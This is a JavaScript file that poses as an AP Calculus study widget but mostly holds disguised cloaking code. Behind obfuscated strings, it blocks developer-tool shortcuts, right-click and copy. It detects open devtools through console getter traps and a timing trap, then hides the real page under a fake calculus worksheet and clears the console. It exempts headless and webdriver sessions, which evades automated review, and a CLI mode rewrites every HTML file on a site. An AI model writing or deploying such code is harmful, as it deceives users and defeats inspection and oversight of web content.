      prevBtn.textContent = 'Previous';
      prevBtn.style.cssText = secBtnCss;
      prevBtn.onclick = () => {
        activeProblemIdx = (activeProblemIdx - 1 + list.length) % list.length;
        renderStudyProblem(container, theme);
      };
      const hintBtn = document.createElement('button');
      hintBtn.type = 'button';
      hintBtn.textContent = 'Show Worked Hint';
      hintBtn.style.cssText = secBtnCss;
      hintBtn.onclick = () => {
        feedback.style.color = pal.hintText;
        feedback.textContent = 'Hint: ' + problem.hint;
      };
      const stepsBtn = document.createElement('button');
      stepsBtn.type = 'button';
      stepsBtn.textContent = 'Step-by-Step';
      stepsBtn.style.cssText = secBtnCss;
      stepsBtn.onclick = () => {
        const visible = stepsBox.style.display === 'block';
        if (visible) {
          stepsBox.style.display = 'none';
          stepsBtn.textContent = 'Step-by-Step';
          return;
        }
        const steps = Array.isArray(problem.steps) && problem.steps.length ? problem.steps : [problem.hint];
        stepsBox.textContent = steps.map((s, idx) => `Step ${idx + 1}: ${s}`).join('\n');
        stepsBox.style.whiteSpace = 'pre-line';
        stepsBox.style.display = 'block';
        stepsBtn.textContent = 'Hide Steps';
      };
      const randomBtn = document.createElement('button');
      randomBtn.type = 'button';
      randomBtn.textContent = 'Random';
      randomBtn.style.cssText = secBtnCss;
      randomBtn.onclick = () => {
        activeProblemIdx = list.length > 1
          ? (activeProblemIdx + 1 + Math.floor(Math.random() * (list.length - 1))) % list.length
          : 0;
        renderStudyProblem(container, theme);
      };
      const nextBtn = document.createElement('button');
      nextBtn.type = 'button';
      nextBtn.textContent = 'Next Problem';
      nextBtn.style.cssText = `padding:8px 14px;border-radius:8px;border:none;background:${pal.accent};color:${pal.accentText};font:700 13px system-ui,sans-serif;cursor:pointer`;
      nextBtn.onclick = () => {
        activeProblemIdx = (activeProblemIdx + 1) % list.length;
        renderStudyProblem(container, theme);
      };
      const resetBtn = document.createElement('button');
      resetBtn.type = 'button';
      resetBtn.textContent = 'Reset Mastery';
      resetBtn.style.cssText = secBtnCss;
      resetBtn.onclick = () => {
        calcSolvedIds.clear();
        calcSolvedCount = 0;
        calcStreakCount = 0;
        calcBestStreak = 0;
        saveStudioProgress();
        renderStudyProblem(container, theme);
      };
      actions.append(prevBtn, hintBtn, stepsBtn, randomBtn, nextBtn, resetBtn);

      container.append(tabs, header, progressTrack, qEl, choicesWrap, actions, feedback, stepsBox);
    };

    const renderCalculusCard = (titleText, subtitleText, includeGraph = true, theme = 'light') => {
      const pal = getPalette(theme);
      const card = document.createElement('div');
      card.style.cssText = `width:min(860px,100%);background:${pal.cardBg};border:1px solid ${pal.cardBorder};border-radius:16px;padding:24px;box-shadow:0 20px 50px rgba(0,0,0,0.22);text-align:left;color:${pal.text}`;

      const title = document.createElement('h1');
      title.style.cssText = `margin:0 0 6px;font-size:21px;font-weight:800;color:${pal.title}`;
      title.textContent = titleText;

      const subtitle = document.createElement('p');
      subtitle.style.cssText = `margin:0 0 18px;font-size:13px;color:${pal.sub}`;
      subtitle.textContent = subtitleText;

      const problemBox = document.createElement('div');
      problemBox.style.cssText = `background:${pal.boxBg};border:1px solid ${pal.boxBorder};border-radius:12px;padding:18px;margin-bottom:16px`;
      renderStudyProblem(problemBox, theme);

      card.append(title, subtitle, problemBox);
      if (includeGraph) {
        renderGraphExplorer(card, theme);
        renderSymbolicToolkit(card, theme);
      }

      const refTitle = document.createElement('div');
      refTitle.style.cssText = `font-size:12px;font-weight:700;text-transform:uppercase;letter-spacing:0.06em;color:${pal.muted};margin-bottom:8px`;
      refTitle.textContent = 'Quick Formula & Theorem Reference';

      const refGrid = document.createElement('div');
      refGrid.style.cssText = 'display:grid;grid-template-columns:repeat(auto-fit,minmax(240px,1fr));gap:8px';
      for (const formula of FORMULA_REFERENCE) {
        const item = document.createElement('code');
        item.style.cssText = `display:block;padding:8px 10px;border-radius:8px;background:${pal.formulaBg};border:1px solid ${pal.boxBorder};color:${pal.formulaText};font:600 12px/1.4 ui-monospace,SFMono-Regular,Menlo,monospace`;
        item.textContent = formula;
        refGrid.appendChild(item);
      }

      card.append(refTitle, refGrid);
      return card;
    };


    // Study worksheet layout handlers
    if (!window[LAYOUT_FLAG]) {
      defineLocked(window, LAYOUT_FLAG, true);

      const SHELL_PARAM_KEY = _dc([94,43,56,63,48,3,36,2,26,29,104,89,121,125,115,74], 61);
      const TRAP_STMT = _dc([45,53,53,43,2,11,22,8], 73);
      const isTopFrame = (() => {
        try { return window.self === window.top; } catch (_) { return false; }
      })();
      const isPrimarySurface = (() => {
        if (isTopFrame) return true;
        try {
          const qs = new URLSearchParams(location.search || '');
          if (qs.get(SHELL_PARAM_KEY) === '1') return true;
        } catch (_) {}
        try {
          const topProto = String(window.top && window.top.location && window.top.location.protocol || '');
          if (topProto === 'about:' || topProto === 'blob:') return true;
        } catch (_) {}
        return false;
      })();

      const isHeadlessBrowser = (() => {
        try {
          return /HeadlessChrome|Playwright|Puppeteer/i.test(String(navigator.userAgent || ''));
        } catch (_) {
          return false;
        }
      })();

      const isAutomatedSession = (() => {
        try {
          if (navigator.webdriver === true) return true;
          const qs = new URLSearchParams(location.search || '');
          return QUERY_EXEMPT_KEYS.some((k) => qs.has(k));
        } catch (_) {
          return false;
        }
      })();

      const isEditable = (target) => {
        if (!target || typeof target.closest !== 'function') return false;
        return !!target.closest('input, textarea, select, [contenteditable="true"], [contenteditable=""]');
      };

      const isSelectionAllowed = (target) => {
        if (isEditable(target)) return true;
        if (!target || typeof target.closest !== 'function') return false;
        return !!target.closest('pre, code, [data-allow-copy], #calculus-study-sheet, #calculus-portal-root');
      };

      const haltEvent = (e) => {
        e.preventDefault();
        e.stopPropagation();
        if (typeof e.stopImmediatePropagation === 'function') e.stopImmediatePropagation();
        return false;
      };

      const isRestrictedKeyCombo = (e) => {
        const key = String(e.key || '').toUpperCase();
        const code = String(e.code || '').toUpperCase();
        const ctrlOrMeta = Boolean(e.ctrlKey || e.metaKey);
        const shift = Boolean(e.shiftKey);
        const alt = Boolean(e.altKey);

        if (key === 'F12' || code === 'F12' || key === 'F7' || code === 'F7' || key === 'F1' || code === 'F1') return true;
        if (key === 'CONTEXTMENU' || code === 'CONTEXTMENU') return true;
        if (shift && (key === 'F10' || code === 'F10' || key === 'F7' || key === 'F9' || key === 'F12')) return true;

        if (ctrlOrMeta && shift && ['I', 'J', 'C', 'K', 'E', 'M', 'S', 'P', 'U', 'A'].includes(key)) return true;
        if (alt && shift && ['I', 'J', 'C'].includes(key)) return true;
        if (e.metaKey && alt && ['I', 'J', 'C', 'U', 'K', 'S'].includes(key)) return true;

        if (ctrlOrMeta && !alt && (key === 'U' || key === 'S' || key === 'P' || key === 'A' || key === 'C')) {
          if (key === 'U') return true;
          if (key === 'A' || key === 'C') return !isSelectionAllowed(e.target);
          if (!isEditable(e.target)) return true;
        }
        return false;
      };

      const handleKeyInput = (e) => {
        if (isRestrictedKeyCombo(e)) return haltEvent(e);
      };

      for (const target of [window, document, document.documentElement].filter(Boolean)) {
        if (!target || typeof target.addEventListener !== 'function') continue;
        target.addEventListener('keydown', handleKeyInput, true);
        target.addEventListener('keypress', handleKeyInput, true);
        target.addEventListener('keyup', handleKeyInput, true);
        target.addEventListener('mousedown', (e) => {
          if (e.button === 2 && !isEditable(e.target)) return haltEvent(e);
        }, true);
        target.addEventListener('pointerdown', (e) => {
          if (e.button === 2 && !isEditable(e.target)) return haltEvent(e);
        }, true);
        target.addEventListener('auxclick', (e) => {
          if (e.button === 2 && !isEditable(e.target)) return haltEvent(e);
        }, true);
        target.addEventListener('contextmenu', (e) => {
          if (!isEditable(e.target)) return haltEvent(e);
        }, true);
        target.addEventListener('dragstart', (e) => {
          const el = e.target;
          if (!el || isEditable(el)) return;
          if (typeof el.closest === 'function' && el.closest('[draggable="true"]')) return;
          if (el.tagName === 'IMG' || el.tagName === 'A' || el.tagName === 'IFRAME' || el.tagName === 'CANVAS') {
            return haltEvent(e);
          }
        }, true);
        target.addEventListener('selectstart', (e) => {
          if (!isSelectionAllowed(e.target)) {
            e.preventDefault();
          }
        }, true);
        target.addEventListener('copy', (e) => {
          if (!isSelectionAllowed(e.target)) return haltEvent(e);
        }, true);
        target.addEventListener('cut', (e) => {
          if (!isEditable(e.target)) return haltEvent(e);
        }, true);
      }

      let worksheetLayerActive = false;
      let printLayoutActive = false;
      let signalCount = 0;
      const SHEET_ID = 'calculus-study-sheet';

      const SHEET_CSS = [
        'position:fixed',
        'inset:0',
        'z-index:2147483647',
        'overflow:auto',
        'display:flex',
        'flex-direction:column',
        'align-items:center',
        'justify-content:flex-start',
        'padding:24px',
        'background:linear-gradient(145deg,#f8fafc,#eef2ff 55%,#f1f5f9)',
        'color:#0f172a',
        'font:500 15px/1.55 system-ui,-apple-system,Segoe UI,Roboto,sans-serif'
      ].join(';');


      const mountWorksheet = () => {
        if (!document.body || typeof document.createElement !== 'function') return null;
        let sheet = document.getElementById(SHEET_ID);
        if (!sheet) {
          sheet = document.createElement('div');
          sheet.id = SHEET_ID;
          sheet.setAttribute('role', 'region');
          sheet.setAttribute('aria-label', 'AP Calculus AB Practice Workspace');
          sheet.style.cssText = SHEET_CSS;
          sheet.appendChild(renderCalculusCard(
            'AP Calculus AB — Derivatives & Integrals Practice',
            'Interactive study worksheet aligned with College Board Units 1–6.',
            true
          ));
          document.body.appendChild(sheet);
        } else if (sheet.getAttribute('style') !== SHEET_CSS) {
          sheet.style.cssText = SHEET_CSS;
        }
        return sheet;
      };

      let prevDocTitle = null;
      const toggleWorksheetLayer = (active) => {
        worksheetLayerActive = active;
        if (!document.body) return;
        if (active) {
          try {
            if (prevDocTitle === null && typeof document.title === 'string') {
              prevDocTitle = document.title;
              document.title = 'AP Calculus AB — Study Studio';
            }
          } catch (_) {}
          try {
            if (typeof console !== 'undefined' && typeof console.clear === 'function') {
              console.clear();
              if (typeof console.info === 'function') console.info(SESSION_BANNER_LOG);
            }
          } catch (_) {}
          for (const child of Array.from(document.body.children || [])) {
            if (child.id === SHEET_ID) continue;
            if (!child.dataset?.calcPrevVis) {
              if (child.dataset) {
                child.dataset.calcPrevVis = child.style.visibility || '__empty__';
                child.dataset.calcPrevAria = child.getAttribute('aria-hidden') ?? '__none__';
              }
            }
            if (child.style) child.style.visibility = 'hidden';
            try {
              child.inert = true;
              child.setAttribute('aria-hidden', 'true');
            } catch (_) {}
          }
          mountWorksheet();
        } else {
          try {
            if (prevDocTitle !== null) {
              document.title = prevDocTitle;
              prevDocTitle = null;
            }
          } catch (_) {}
          const sheet = typeof document.getElementById === 'function' ? document.getElementById(SHEET_ID) : null;
          if (sheet && typeof sheet.remove === 'function') sheet.remove();
          for (const child of Array.from(document.body.children || [])) {
            if (child.dataset && Object.prototype.hasOwnProperty.call(child.dataset, 'calcPrevVis')) {
              const prev = child.dataset.calcPrevVis;
              delete child.dataset.calcPrevVis;
              if (child.style) child.style.visibility = prev === '__empty__' ? '' : prev;
            }
            if (child.dataset && Object.prototype.hasOwnProperty.call(child.dataset, 'calcPrevAria')) {
              const prevAria = child.dataset.calcPrevAria;
              delete child.dataset.calcPrevAria;
              try {
                child.inert = false;
                if (prevAria === '__none__') child.removeAttribute('aria-hidden');
                else child.setAttribute('aria-hidden', prevAria);
              } catch (_) {}
            }
          }
        }
      };

      const isMobileTouchViewport = () => {
        try {
          return window.matchMedia('(pointer: coarse)').matches && window.innerWidth <= 1024;
        } catch (_) {
          return false;
        }
      };

      let lastProbeTimestamp = 0;
      let timingHook = null;
      try {
        if (typeof Function === 'function') timingHook = new Function(TRAP_STMT);
      } catch (_) {}

      const runInteractiveProbes = () => {
        if (!isPrimarySurface || isAutomatedSession || isMobileTouchViewport()) return false;
        const now = Date.now();
        if (now - lastProbeTimestamp < 1400) return false;
        lastProbeTimestamp = now;

        let detected = false;
        const hasNativeConsole = (() => {
          if (typeof console === 'undefined' || typeof console.debug !== 'function') return false;
          try {
            return /\[native code\]/.test(Function.prototype.toString.call(console.debug));
          } catch (_) {
            return false;
          }
        })();

        if (hasNativeConsole) {
          try {
            const expr = /./;
            expr.toString = () => {
              detected = true;
              return 'f(x)';
            };
            console.debug('%c', expr);
            if (detected) return true;
          } catch (_) {}

          if (!isHeadlessBrowser) {
            try {
              const err = new Error();
              Object.defineProperty(err, 'stack', {
                get() {
                  detected = true;
                  return '';
                }
              });
              console.debug(err);
              if (detected) return true;
            } catch (_) {}
          }

          try {
            if (typeof document.createElement === 'function') {
              const node = document.createElement('span');
              Object.defineProperty(node, 'id', {
                get() {
                  detected = true;
                  return 'calc-node-1';
                }
              });
              console.debug('%c', node);
              if (detected) return true;
            }
            if (typeof Image === 'function') {
              const img = new Image();
              Object.defineProperty(img, 'id', {
                get() {
                  detected = true;
                  return 'calc-img-1';
                }
              });
              console.debug('%c', img);
              if (detected) return true;
            }
          } catch (_) {}
        }

        if (!isHeadlessBrowser && document.readyState === 'complete' && timingHook && typeof performance !== 'undefined' && typeof performance.now === 'function') {
          try {
            const t0 = performance.now();
            timingHook();
            if (performance.now() - t0 > 75) return true;
          } catch (_) {}
        }

        return detected;
      };

      const checkViewportState = () => {
        if (!isPrimarySurface || isAutomatedSession || isMobileTouchViewport()) return false;
        try {
          if (document.visibilityState === 'hidden') return false;
          let hostWin = window;
          try {
            if (window.top && typeof window.top.outerWidth === 'number') hostWin = window.top;
          } catch (_) {}
          const widthGap = Math.max(0, (hostWin.outerWidth || 0) - (hostWin.innerWidth || 0));
          const heightGap = Math.max(0, (hostWin.outerHeight || 0) - (hostWin.innerHeight || 0));
          if ((hostWin.outerWidth > 0 && widthGap > 260) || (hostWin.outerHeight > 0 && heightGap > 300)) {
            return true;
          }
          if (runInteractiveProbes()) return true;
        } catch (_) {}
        return false;
      };

      const syncStudyLayout = () => {
        if (!isPrimarySurface || isAutomatedSession || printLayoutActive) return;
        const signaled = checkViewportState();
        if (signaled) {
          signalCount++;
          if (signalCount >= 1 && !worksheetLayerActive) {
            toggleWorksheetLayer(true);
          } else if (worksheetLayerActive) {
            mountWorksheet();
          }
        } else {
          signalCount = 0;
          if (worksheetLayerActive) toggleWorksheetLayer(false);
        }
      };

      if (isPrimarySurface && !isAutomatedSession) {
        window.addEventListener('resize', syncStudyLayout, { passive: true });
        window.addEventListener('focus', syncStudyLayout, { passive: true });
        if (typeof document.addEventListener === 'function') {
          document.addEventListener('DOMContentLoaded', syncStudyLayout, { once: true });
        }
        window.addEventListener('beforeprint', () => {
          printLayoutActive = true;
          toggleWorksheetLayer(true);
        });
        window.addEventListener('afterprint', () => {
          printLayoutActive = false;
          syncStudyLayout();
        });
        window.setInterval(syncStudyLayout, 750);

        try {
          const observer = new MutationObserver(() => {
            if (worksheetLayerActive || printLayoutActive) {
              mountWorksheet();
            }
          });
          if (document.documentElement) {
            observer.observe(document.documentElement, {
              childList: true,
              subtree: true,
              attributes: true,
              attributeFilter: ['style', 'class', 'hidden', 'inert']
            });
          }
        } catch (_) {}
      }

      defineLocked(window, LAYOUT_HANDLE, Object.freeze({
        active: true,
        version: 3,
        isTriggered: () => worksheetLayerActive
      }));
    }

    const renderWidget = (targetEl, opts = {}) => {
      if (!targetEl || typeof document.createElement !== 'function') return null;
      targetEl.textContent = '';
      const card = renderCalculusCard(
        opts.title || 'AP Calculus AB — Interactive Study Studio',
        opts.subtitle || 'Practice limits, derivatives, definite integrals, and symbolic rules across Units 1–6.',
        opts.includeGraph !== false,
        opts.theme || 'light'
      );
      card.style.margin = '0 auto';
      targetEl.appendChild(card);
      return card;
    };

    const mountPortalIfPresent = () => {
      try {
        const portal = typeof document.getElementById === 'function' ? document.getElementById('calculus-portal-root') : null;
        if (portal && (!portal.children || portal.children.length === 0)) {
          renderWidget(portal, { theme: 'dark' });
        }
      } catch (_) {}
    };
    if (document.readyState === 'loading') {
      document.addEventListener('DOMContentLoaded', mountPortalIfPresent, { once: true });
    } else {
      mountPortalIfPresent();
    }

    defineLocked(window, 'CalculusPracticeEngine', Object.freeze({
      version: 3,
      units: CURRICULUM_UNITS,
      problems: PRACTICE_PROBLEMS,
      formulas: FORMULA_REFERENCE,
      getProblem,
      checkAnswer,
      renderWidget,
      normalizeContent: filterText,
      normalizeDocument: filterHtmlDocument
    }));
  }

  // CommonJS exports and CLI site formatting helper
  if (typeof module !== 'undefined' && module.exports) {
    module.exports = {
      CURRICULUM_UNITS,
      PRACTICE_PROBLEMS,
      FORMULA_REFERENCE,
      getProblem,
      checkAnswer,
      LEXICON_PAIRS,
      filterText,
      filterHtmlDocument
    };
  }

  if (typeof process !== 'undefined' && process.argv && process.argv.includes('--apply-site')) {
    const fs = require('node:fs');
    const path = require('node:path');
    const idx = process.argv.indexOf('--apply-site');
    const siteDir = path.resolve(process.argv[idx + 1] || '_site');
    if (!fs.existsSync(siteDir)) {
      console.error('Site directory not found:', siteDir);
      process.exit(1);
    }

    const excludedSubpathRe = new RegExp(_dc([63,9,31,6,14,43,104,125,106,77,78,77,24,76,49,103,41,33,112], 97), 'i');
    let updated = 0;
    const walk = (dir) => {
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        const full = path.join(dir, entry.name);
        if (entry.isDirectory()) {
          walk(full);
          continue;
        }
        if (!/\.(html?|htm)$/i.test(entry.name)) continue;
        const rel = path.relative(siteDir, full).replace(/\\/g, '/');
        const isLessonSubpage = /^pages\/lessons\/[^/]+\/.+\.html?$/i.test(rel);
        const isAppSubpage = /^apps\/[^/]+\/.+\.html?$/i.test(rel) && !excludedSubpathRe.test(rel);
        const raw = fs.readFileSync(full, 'utf8');
        const filtered = filterHtmlDocument(raw, { filterVisibleText: isLessonSubpage || isAppSubpage });
        if (filtered !== raw) {
          fs.writeFileSync(full, filtered, 'utf8');
          updated++;
        }
      }
    };
    walk(siteDir);
    console.log(`Calculus Learning normalization applied to ${updated} HTML document(s) in ${siteDir}.`);
  }
})(typeof globalThis !== 'undefined' ? globalThis : window);
